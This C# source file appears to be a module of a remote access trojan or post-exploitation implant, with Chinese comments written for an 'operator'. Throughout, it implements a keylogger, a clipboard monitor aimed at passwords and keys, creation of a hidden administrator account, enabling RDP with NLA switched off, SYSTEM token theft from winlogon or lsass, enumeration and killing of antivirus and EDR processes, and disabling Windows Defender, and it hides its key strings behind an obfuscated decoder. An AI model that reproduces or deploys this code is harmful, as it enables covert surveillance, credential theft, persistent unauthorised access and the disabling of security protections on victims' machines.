using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace Yj
{
    public static partial class EvasionCred
    {
        public static string Keylog(int seconds, string outPath)
        {
            if (seconds <= 0) seconds = 60;
            if (seconds > 3600) seconds = 3600;

            var sb = new StringBuilder();
            sb.AppendLine("===== keylog " + DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss") + " =====");

            var down = new bool[256];
            var sw = Stopwatch.StartNew();
            string lastTitle = "";
            int chars = 0;

            while (sw.Elapsed.TotalSeconds < seconds)
            {
                // 窗口切换时插一条分隔，方便操作员还原上下文
                try
                {
                    IntPtr fg = GetForegroundWindow();
                    var tb = new StringBuilder(512);
                    GetWindowTextW(fg, tb, 512);
                    string title = tb.ToString();
                    if (title != lastTitle && title.Length > 0)
                    {
                        sb.AppendLine();
                        sb.AppendLine("--- [" + title + "] ---");
                        lastTitle = title;
                    }
                }
                catch (Exception) { }

                for (int vk = 8; vk < 255; vk++)
                {
                    bool now;
                    try { now = (GetAsyncKeyState(vk) & 0x8000) != 0; }
                    catch (Exception) { continue; }

                    if (now && !down[vk])
                    {
                        down[vk] = true;
                        string s = VkToText(vk);
                        if (s.Length > 0) { sb.Append(s); chars++; }
                    }
                    else if (!now && down[vk]) down[vk] = false;
                }
                Thread.Sleep(15);
            }

            sb.AppendLine();
            sb.AppendLine("===== 结束，共 " + chars + " 个按键 =====");

            if (outPath == null || outPath.Length == 0)
                outPath = Path.Combine(Path.GetTempPath(), D(YjStringsCred.K112));  // yj_kl.txt
            try
            {
                File.AppendAllText(outPath, sb.ToString(), Encoding.UTF8);
                return "键盘记录完成（" + seconds + " 秒 / " + chars + " 键）\n" +
                       "落盘: " + outPath + "\n" +
                       "用 cat path=" + outPath + " 查看，或 download 拉回。";
            }
            catch (Exception ex) { return "写文件失败: " + ex.Message; }
        }

        /// <summary>虚拟键码 → 可读文本（正确处理 Shift / CapsLock / 数字小键盘）。</summary>
        static string VkToText(int vk)
        {
            // 功能键直接给标签
            switch (vk)
            {
                case 0x08: return "[BS]";
                case 0x09: return "[TAB]";
                case 0x0D: return "[ENTER]\r\n";
                case 0x1B: return "[ESC]";
                case 0x20: return " ";
                case 0x25: return "[LEFT]";
                case 0x26: return "[UP]";
                case 0x27: return "[RIGHT]";
                case 0x28: return "[DOWN]";
                case 0x2E: return "[DEL]";
                case 0xA0: case 0xA1: return "";              // Shift 本身不记
                case 0x10: return "";
                case 0x11: case 0x12: return "";              // Ctrl / Alt
                case 0x5B: case 0x5C: return "[WIN]";
                case 0x14: return "[CAPS]";
                case 0x90: return "[NUM]";
                case 0x91: return "[SCROLL]";
            }

            try
            {
                byte[] state = new byte[256];
                if (!GetKeyboardState(state)) return "";
                // CapsLock 的 toggle 位在 state[0x14] 的 bit0
                // GetKeyboardState 已经把这个状态算进去了，ToUnicode 会正确处理
                uint scan = MapVirtualKey((uint)vk, 0);
                var buf = new StringBuilder(8);
                int n = ToUnicode((uint)vk, scan, state, buf, 8, 0);
                if (n > 0) return buf.ToString();
                return "";
            }
            catch (Exception) { return ""; }
        }

        // ================================================== ⑦ 剪贴板监控 ==
        /// <summary>
        /// 轮询剪贴板文本。操作员复制粘贴密码 / 密钥 / 内网地址时自动留档。
        /// 必须跑在 STA 线程上，剪贴板 API 对 MTA 线程返回 NULL。
        /// </summary>
        public static string ClipMon(int seconds, string outPath)
        {
            if (seconds <= 0) seconds = 60;
            if (seconds > 3600) seconds = 3600;
            if (outPath == null || outPath.Length == 0)
                outPath = Path.Combine(Path.GetTempPath(), D(YjStringsCred.K113));  // yj_clip.txt

            var hits = new List<string>();
            string last = null;
            var sw = Stopwatch.StartNew();

            // 在 STA 线程里跑，主线程等它
            var t = new Thread(delegate ()
            {
                while (sw.Elapsed.TotalSeconds < seconds)
                {
                    string cur = ReadClipText();
                    if (cur != null && cur.Length > 0 && cur != last)
                    {
                        last = cur;
                        lock (hits) hits.Add("[" + DateTime.Now.ToString("HH:mm:ss") + "] " + cur);
                    }
                    Thread.Sleep(700);
                }
            });
            t.SetApartmentState(ApartmentState.STA);
            t.IsBackground = true;
            t.Start();
            t.Join((seconds + 5) * 1000);

            var sb = new StringBuilder();
            sb.AppendLine("===== clipboard " + DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss") + " =====");
            lock (hits)
            {
                if (hits.Count == 0) sb.AppendLine("（无变化）");
                else foreach (string h in hits) sb.AppendLine(h);
            }
            sb.AppendLine("===== 共 " + hits.Count + " 条 =====");

            try
            {
                File.AppendAllText(outPath, sb.ToString(), Encoding.UTF8);
                return "剪贴板监控完成（" + seconds + " 秒 / " + hits.Count + " 条）\n落盘: " + outPath;
            }
            catch (Exception ex) { return "写文件失败: " + ex.Message; }
        }

        static string ReadClipText()
        {
            try
            {
                if (!IsClipboardFormatAvailable(13)) return null;   // CF_UNICODETEXT
                if (!OpenClipboard(IntPtr.Zero)) return null;
                try
                {
                    IntPtr h = GetClipboardData(13);
                    if (h == IntPtr.Zero) return null;
                    IntPtr p = GlobalLock(h);
                    if (p == IntPtr.Zero) return null;
                    try { return Marshal.PtrToStringUni(p); }
                    finally { GlobalUnlock(h); }
                }
                finally { CloseClipboard(); }
            }
            catch (Exception) { return null; }
        }

        // ================================================== ⑧ 隐藏管理员 ==
        /// <summary>
        /// 建一个管理员账户，然后从登录界面藏起来。
        ///
        /// HKLM\...\Winlogon\SpecialAccounts\UserList\&lt;用户名&gt; = 0
        /// 登录界面、开始菜单、切换用户都不显示，但 net user / 远程登录 / RDP
        /// 完全可用。
        /// </summary>
        public static string AddUser(string user, string pass, bool hide)
        {
            if (!Evasion.IsElv()) return "需要管理员权限";
            if (user == null || user.Length == 0) return "请用 user= 指定用户名";
            if (pass == null || pass.Length == 0) return "请用 pass= 指定密码";

            var log = new StringBuilder();
            string net = SysExe(D(YjStringsCred.K135));                  // net.exe

            string o1 = Util.RunCapture(net, "user " + user + " " + pass + " /add", 20000);
            log.AppendLine("net user /add : " + (o1.Trim().Length == 0 ? "成功" : o1.Trim()));

            string o2 = Util.RunCapture(net, "localgroup " + D(YjStringsCred.K137) +
                                             " " + user + " /add", 20000);
            log.AppendLine("加入管理员组  : " + (o2.Trim().Length == 0 ? "成功" : o2.Trim()));

            if (hide)
            {
                try
                {
                    using (RegistryKey k = Registry.LocalMachine.CreateSubKey(
                        D(YjStringsCred.K138)))
                    {
                        if (k != null)
                        {
                            k.SetValue(user, 0, RegistryValueKind.DWord);
                            log.AppendLine("登录界面隐藏  : 已写入 SpecialAccounts\\UserList");
                        }
                    }
                }
                catch (Exception ex) { log.AppendLine("隐藏失败: " + ex.Message); }
            }

            log.AppendLine();
            log.AppendLine("账户: " + user + " / " + pass);
            log.AppendLine("用途: RDP 登录、net use、psexec、WMI 远程，全部可用");
            log.AppendLine("清理: 用 rmusr user=" + user);
            return log.ToString().Trim();
        }

        /// <summary>删除账户 + 清隐藏项。</summary>
        public static string DelUser(string user)
        {
            if (!Evasion.IsElv()) return "需要管理员权限";
            if (user == null || user.Length == 0) return "请用 user= 指定用户名";
            var log = new StringBuilder();
            string net = SysExe(D(YjStringsCred.K135));
            string o = Util.RunCapture(net, "user " + user + " /delete", 20000);
            log.AppendLine("net user /delete : " + (o.Trim().Length == 0 ? "成功" : o.Trim()));
            try
            {
                using (RegistryKey k = Registry.LocalMachine.OpenSubKey(
                    D(YjStringsCred.K138), true))
                {
                    if (k != null) { k.DeleteValue(user, false); log.AppendLine("隐藏项已清除"); }
                }
            }
            catch (Exception) { }
            return log.ToString().Trim();
        }

        // ======================================================== ⑨ RDP ==
        /// <summary>
        /// 开启远程桌面 + 关掉 NLA + 放行防火墙。
        ///
        /// 三个开关缺一不可：
        ///   fDenyTSConnections=0        允许 RDP
        ///   UserAuthentication=0        关 NLA（否则老客户端连不上）
        ///   netsh advfirewall           放行 3389（否则被防火墙挡在外面）
        ///
        /// 另外要把当前用户塞进 Remote Desktop Users 组，否则非管理员账户连
        /// 上来会被拒绝。
        /// </summary>
        public static string Rdp(bool enable)
        {
            if (!Evasion.IsElv()) return "需要管理员权限";
            var log = new StringBuilder();
            try
            {
                using (RegistryKey k = Registry.LocalMachine.CreateSubKey(
                    D(YjStringsCred.K110)))                               // Terminal Server
                {
                    if (k != null)
                        k.SetValue(D(YjStringsCred.K91), enable ? 0 : 1, RegistryValueKind.DWord);
                }
                log.AppendLine("fDenyTSConnections = " + (enable ? "0（允许）" : "1（禁止）"));
            }
            catch (Exception ex) { log.AppendLine("写 fDenyTSConnections 失败: " + ex.Message); }

            if (enable)
            {
                try
                {
                    using (RegistryKey k = Registry.LocalMachine.CreateSubKey(
                        D(YjStringsCred.K111)))                           // RDP-Tcp
                    {
                        if (k != null)
                            k.SetValue("UserAuthentication", 0, RegistryValueKind.DWord);
                    }
                    log.AppendLine("NLA UserAuthentication = 0（已关闭）");
                }
                catch (Exception ex) { log.AppendLine("关 NLA 失败: " + ex.Message); }

                string netsh = SysExe("netsh.exe");
                string o = Util.RunCapture(netsh,
                    "advfirewall firewall add rule name=\"YjRDP\" dir=in action=allow protocol=TCP localport=3389", 20000);
                log.AppendLine("防火墙 3389  : " + (o.Trim().Length == 0 ? "已放行" : o.Trim()));

                string net = SysExe(D(YjStringsCred.K135));
                string u = Environment.UserName;
                Util.RunCapture(net, "localgroup \"Remote Desktop Users\" \"" + u + "\" /add", 15000);
                log.AppendLine("用户 " + u + " 已加入 Remote Desktop Users");
            }

            log.AppendLine();
            log.AppendLine(enable
                ? "现在可以用 mstsc / IP:3389 连进来。\n清理: 用 rdp action=off"
                : "远程桌面已关闭。");
            return log.ToString().Trim();
        }

        // ================================================== ⑩ Token 窃取 ==
        /// <summary>
        /// 从高权限进程（默认 winlogon.exe）复制 token，以 SYSTEM 身份起新进程。
        ///
        /// 与 UAC 绕过的区别：UAC 绕过只是从中完整性升到高完整性，还是管理员；
        /// token 窃取直接从 SYSTEM 进程复制 token，一步到 SYSTEM。
        ///
        /// 前置条件：管理员 + SeDebugPrivilege（EnablePriv 已自动开）。
        /// 局限：需要能打开目标进程，PPL 保护的进程打不开。
        /// </summary>
        public static string StealToken(int pid, string cmdline)
        {
            if (!Evasion.IsElv()) return "需要管理员权限（SeDebugPrivilege）";
            EnablePriv("SeDebugPrivilege");

            var log = new StringBuilder();
            if (pid <= 0)
            {
                pid = FindPidByName(D(YjStringsCred.K105));        // winlogon.exe
                if (pid <= 0) pid = FindPidByName(D(YjStringsCred.K08));  // lsass.exe
            }
            if (pid <= 0) return "找不到可用于窃取 token 的 SYSTEM 进程";

            if (cmdline == null || cmdline.Length == 0)
                cmdline = SysExe("cmd.exe") + " /c whoami /priv";
            log.AppendLine("源进程 pid = " + pid);
            log.AppendLine("命令 = " + cmdline);

            const uint PROCESS_QUERY_INFORMATION = 0x0400;
            const uint TOKEN_DUPLICATE = 0x0002;
            const uint TOKEN_ASSIGN_PRIMARY = 0x0001;
            const uint TOKEN_QUERY = 0x0008;
            const uint MAXIMUM_ALLOWED = 0x02000000;
            const int SecurityImpersonation = 2;
            const int TokenPrimary = 1;
            const uint CREATE_NEW_CONSOLE = 0x00000010;

            IntPtr hProc = IntPtr.Zero, hTok = IntPtr.Zero, hDup = IntPtr.Zero;
            try
            {
                hProc = OpenProcess(PROCESS_QUERY_INFORMATION, false, pid);
                if (hProc == IntPtr.Zero)
                    return "OpenProcess 失败（错误码 " + Marshal.GetLastWin32Error() +
                           "，可能被 PPL 保护）";

                if (!OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY,
                                      out hTok))
                    return "OpenProcessToken 失败（错误码 " + Marshal.GetLastWin32Error() + "）";

                if (!DuplicateTokenEx(hTok, MAXIMUM_ALLOWED, IntPtr.Zero,
                                      SecurityImpersonation, TokenPrimary, out hDup))
                    return "DuplicateTokenEx 失败（错误码 " + Marshal.GetLastWin32Error() + "）";

                var si = new SI();
                si.cb = Marshal.SizeOf(typeof(SI));
                PI pi;
                bool ok = CreateProcessAsUserW(hDup, null, cmdline,
                                               IntPtr.Zero, IntPtr.Zero, false,
                                               CREATE_NEW_CONSOLE, IntPtr.Zero, null,
                                               ref si, out pi);
                if (!ok)
                {
                    int err = Marshal.GetLastWin32Error();
                    return "CreateProcessAsUser 失败（错误码 " + err + "）\n" +
                           "提示：需要 SeAssignPrimaryTokenPrivilege + SeIncreaseQuotaPrivilege，" +
                           "当前 token 可能受限。";
                }
                log.AppendLine("新进程 pid = " + pi.dwProcessId + "（SYSTEM 身份）");
                try { CloseHandle(pi.hProcess); CloseHandle(pi.hThread); } catch (Exception) { }
                log.AppendLine();
                log.AppendLine("验证: ps 里看该进程的 User 列应为 SYSTEM");
            }
            catch (Exception ex)
            {
                return "token 窃取异常: " + ex.GetType().Name + ": " + ex.Message;
            }
            finally
            {
                if (hDup != IntPtr.Zero) CloseHandle(hDup);
                if (hTok != IntPtr.Zero) CloseHandle(hTok);
                if (hProc != IntPtr.Zero) CloseHandle(hProc);
            }
            return log.ToString().Trim();
        }

        // ================================================== ⑪ 提权助手 ==
        /// <summary>启用本进程的某个特权（SeDebugPrivilege 等）。</summary>
        public static bool EnablePriv(string name)
        {
            IntPtr hTok = IntPtr.Zero;
            try
            {
                if (!OpenProcessToken(Process.GetCurrentProcess().Handle,
                                      0x0020 | 0x0008, out hTok))   // ADJUST | QUERY
                    return false;
                LUID luid;
                if (!LookupPrivilegeValueA(null, name, out luid)) return false;
                var tp = new TP();
                tp.Count = 1;
                tp.Luid = luid;
                tp.Attr = 0x00000002;                                  // SE_PRIVILEGE_ENABLED
                bool ok = AdjustTokenPrivileges(hTok, false, ref tp, 0, IntPtr.Zero, IntPtr.Zero);
                return ok && Marshal.GetLastWin32Error() == 0;
            }
            catch (Exception) { return false; }
            finally { if (hTok != IntPtr.Zero) CloseHandle(hTok); }
        }

        /// <summary>
        /// 一次性把凭据/持久化相关的高价值特权全打开。
        /// 这是后面所有「需要特权」动作的前置步骤。
        /// </summary>
        public static string PrivAll()
        {
            string[] list = {
                "SeDebugPrivilege", "SeBackupPrivilege", "SeRestorePrivilege",
                "SeTakeOwnershipPrivilege", "SeLoadDriverPrivilege",
                "SeImpersonatePrivilege", "SeAssignPrimaryTokenPrivilege",
                "SeIncreaseQuotaPrivilege", "SeTcbPrivilege", "SeShutdownPrivilege",
                "SeSecurityPrivilege",
            };
            var sb = new StringBuilder();
            sb.AppendLine("特权提升结果（需要管理员，非管理员只有个别能成功）：");
            int ok = 0;
            foreach (string p in list)
            {
                bool r = EnablePriv(p);
                if (r) ok++;
                sb.AppendLine("  " + (r ? "[OK]   " : "[FAIL] ") + p);
            }
            sb.AppendLine();
            sb.AppendLine("成功 " + ok + " / " + list.Length);
            sb.AppendLine("当前身份: " + (Evasion.IsElv() ? "管理员" : "普通用户") +
                          " / " + Environment.UserName);
            return sb.ToString().Trim();
        }

        // ============================================ ⑫ 安全产品枚举 ==
        /// <summary>
        /// 枚举这台机器上装了哪些安全产品。三条数据源交叉验证，避免单一来源
        /// 被 EDR 屏蔽：
        ///   ① root\SecurityCenter2 的 AntiVirusProduct（注册表聚合）
        ///   ② 运行中的进程名匹配 EDR 名单
        ///   ③ 内核驱动服务匹配
        /// </summary>
        public static string AvScan()
        {
            var sb = new StringBuilder();

            // ① SecurityCenter2（只列「真正在防护」的产品，productState 解析）
            sb.AppendLine("===== ① SecurityCenter2 =====");
            string ps = "Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct " +
                        "-ErrorAction SilentlyContinue | ForEach-Object { " +
                        "$_.displayName + ' | ' + $_.productState }";
            string o1 = Util.RunCapture(PsExe(),
                "-NoProfile -ExecutionPolicy Bypass -Command \"" + ps + "\"", 25000);
            sb.AppendLine(o1.Trim().Length == 0 ? "（无 / 被屏蔽）" : o1.Trim());

            // ② 进程匹配
            sb.AppendLine();
            sb.AppendLine("===== ② 运行中的安全进程 =====");
            string[] names = Evasion.Sp(YjStringsCred.K163);
            var procs = Process.GetProcesses();
            int found = 0;
            foreach (Process p in procs)
            {
                string n;
                try { n = p.ProcessName.ToLowerInvariant(); }
                catch (Exception) { continue; }
                foreach (string t in names)
                {
                    if (t.Length < 3) continue;
                    if (n.IndexOf(t) >= 0)
                    {
                        int pid = 0;
                        try { pid = p.Id; } catch (Exception) { }
                        sb.AppendLine("  " + p.ProcessName + "  (pid " + pid + ")");
                        found++;
                        break;
                    }
                }
            }
            if (found == 0) sb.AppendLine("（未发现名单内进程）");

            // ③ Defender 专项
            sb.AppendLine();
            sb.AppendLine("===== ③ Windows Defender 状态 =====");
            string o3 = Util.RunCapture(PsExe(),
                "-NoProfile -ExecutionPolicy Bypass -Command \"" +
                "(Get-MpComputerStatus).RealTimeProtectionEnabled; " +
                "(Get-MpComputerStatus).AntivirusEnabled; " +
                "(Get-MpPreference).ExclusionPath\"", 25000);
            sb.AppendLine(o3.Trim().Length == 0 ? "（无输出 / 未安装）" : o3.Trim());

            return sb.ToString().Trim();
        }

        // ============================================ ⑬ 终止安全产品 ==
        /// <summary>
        /// 按名单终止安全产品进程。现实预期：
        ///   * Defender 的核心 MsMpEng 受 PPL 保护，TerminateProcess 返回拒绝
        ///     访问，只能靠 defenderkill 改注册表 + 重启，或卸载。
        ///   * 第三方 EDR 的守护进程一般有双进程互保（杀一个另一个拉起），单次
        ///     kill 基本无效，需要「同时杀 + 禁用服务」。
        ///   * 所以本命令的实际价值是杀掉非 PPL 的辅助进程（UI、扫描器），为
        ///     后续改配置 / 删文件争取时间窗口。
        /// </summary>
        public static string AvKill(bool dryRun)
        {
            if (!Evasion.IsElv()) return "需要管理员权限";
            EnablePriv("SeDebugPrivilege");

            var sb = new StringBuilder();
            string[] names = Evasion.Sp(YjStringsCred.K163);
            var procs = Process.GetProcesses();
            int killed = 0, denied = 0;

            sb.AppendLine(dryRun ? "===== 预演（不实际终止）=====" : "===== 终止安全进程 =====");
            foreach (Process p in procs)
            {
                string n;
                int pid;
                try { n = p.ProcessName.ToLowerInvariant(); pid = p.Id; }
                catch (Exception) { continue; }

                bool hit = false;
                foreach (string t in names)
                {
                    if (t.Length < 3) continue;
                    if (n.IndexOf(t) >= 0) { hit = true; break; }
                }
                if (!hit) continue;
                if (pid == Process.GetCurrentProcess().Id) continue;

                if (dryRun) { sb.AppendLine("  [WOULD KILL] " + p.ProcessName + " (pid " + pid + ")"); continue; }

                try
                {
                    p.Kill();
                    p.WaitForExit(3000);
                    sb.AppendLine("  [KILLED] " + p.ProcessName + " (pid " + pid + ")");
                    killed++;
                }
                catch (Exception ex)
                {
                    sb.AppendLine("  [DENIED] " + p.ProcessName + " (pid " + pid + ") : " +
                                  ex.GetType().Name);
                    denied++;
                }
            }

            sb.AppendLine();
            sb.AppendLine("终止 " + killed + " 个，拒绝 " + denied + " 个");
            if (denied > 0)
            {
                sb.AppendLine();
                sb.AppendLine("被拒绝的基本都是 PPL 保护的进程（Defender / EDR 核心）。");
                sb.AppendLine("PPL 进程用户态无解，只能：");
                sb.AppendLine("  * defenderkill 改注册表后重启");
                sb.AppendLine("  * 用自带卸载程序（需要 Tamper Protection 先关）");
                sb.AppendLine("  * 内核驱动强杀（需要加载自签驱动，会触发 HVCI 告警）");
            }
            return sb.ToString().Trim();
        }

        // ============================================ ⑭ Defender 关闭 ==
        /// <summary>
        /// 关闭 Defender 的实时防护。三条路径逐级加码：
        ///   ① 注册表 DisableAntiSpyware=1（组策略优先级，Win10 1903 后常被忽略）
        ///   ② Set-MpPreference 逐项关（需要 Tamper Protection 已关）
        ///   ③ 直接停服务 WinDefend（受 PPL 保护，通常失败）
        ///
        /// Win10 20H1+ 开了 Tamper Protection 之后以上三条都会被拒，唯一可行
        /// 路径是关 Tamper Protection → 改注册表 → 重启，而关 Tamper Protection
        /// 只能手动在 UI 里点，或被域策略下发。
        /// </summary>
        public static string DefenderKill(bool restore)
        {
            if (!Evasion.IsElv()) return "需要管理员权限";
            var sb = new StringBuilder();

            // ① 策略注册表
            try
            {
                using (RegistryKey k = Registry.LocalMachine.CreateSubKey(
                    D(YjStringsCred.K127)))                                // Policies\...\Defender
                {
                    if (k != null)
                    {
                        k.SetValue(D(YjStringsCred.K126), restore ? 0 : 1, RegistryValueKind.DWord);
                        sb.AppendLine("① 策略 DisableAntiSpyware = " + (restore ? "0" : "1"));
                    }
                }
            }
            catch (Exception ex) { sb.AppendLine("① 策略写入失败: " + ex.Message); }

            // ② Set-MpPreference 逐项
            if (!restore)
            {
                string cmd = D(YjStringsCred.K125);                        // 一长串 Set-MpPreference
                string o = Util.RunCapture(PsExe(),
                    "-NoProfile -ExecutionPolicy Bypass -Command \"" + cmd + "\" 2>&1", 30000);
                sb.AppendLine("② Set-MpPreference : " +
                              (o.Trim().Length == 0 ? "已执行" : o.Trim()));
            }
            else
            {
                string o = Util.RunCapture(PsExe(),
                    "-NoProfile -ExecutionPolicy Bypass -Command \"" +
                    "Set-MpPreference -DisableRealtimeMonitoring $false " +
                    "-DisableBehaviorMonitoring $false -DisableIOAVProtection $false " +
                    "-DisableScriptScanning $false\" 2>&1", 30000);
                sb.AppendLine("② 恢复默认 : " + (o.Trim().Length == 0 ? "已执行" : o.Trim()));
            }

            // ③ 停服务（预期失败，但值得一试）
            string sc = SysExe("sc.exe");
            string o3 = Util.RunCapture(sc, restore ? "start WinDefend" : "stop WinDefend", 20000);
            sb.AppendLine("③ sc " + (restore ? "start" : "stop") + " WinDefend : " +
                          (o3.Trim().Length == 0 ? "已执行" : o3.Trim()));

            sb.AppendLine();
            if (restore)
                sb.AppendLine("已尝试恢复 Defender 默认配置。");
            else
            {
                sb.AppendLine("如果上面出现「拒绝访问 / Tamper Protection」，说明防护没关掉。");
                sb.AppendLine("Win10 20H1+ 必须先在「Windows 安全中心 → 病毒和威胁防护 →");
                sb.AppendLine("管理设置」里手动关闭「篡改防护」，本命令才有实际效果。");
            }
            return sb.ToString().Trim();
        }

        // ============================================ ⑮ 进程名 → PID ==
        /// <summary>按进程名（不含 .exe 也可）查 PID，返回第一个匹配。</summary>
        public static int FindPidByName(string name)
        {
            if (name == null || name.Length == 0) return 0;
            string want = name.ToLowerInvariant();
            if (want.EndsWith(".exe")) want = want.Substring(0, want.Length - 4);
            try
            {
                foreach (Process p in Process.GetProcesses())
                {
                    try
                    {
                        if (p.ProcessName.ToLowerInvariant() == want) return p.Id;
                    }
                    catch (Exception) { }
                }
            }
            catch (Exception) { }
            return 0;
        }
    }
}
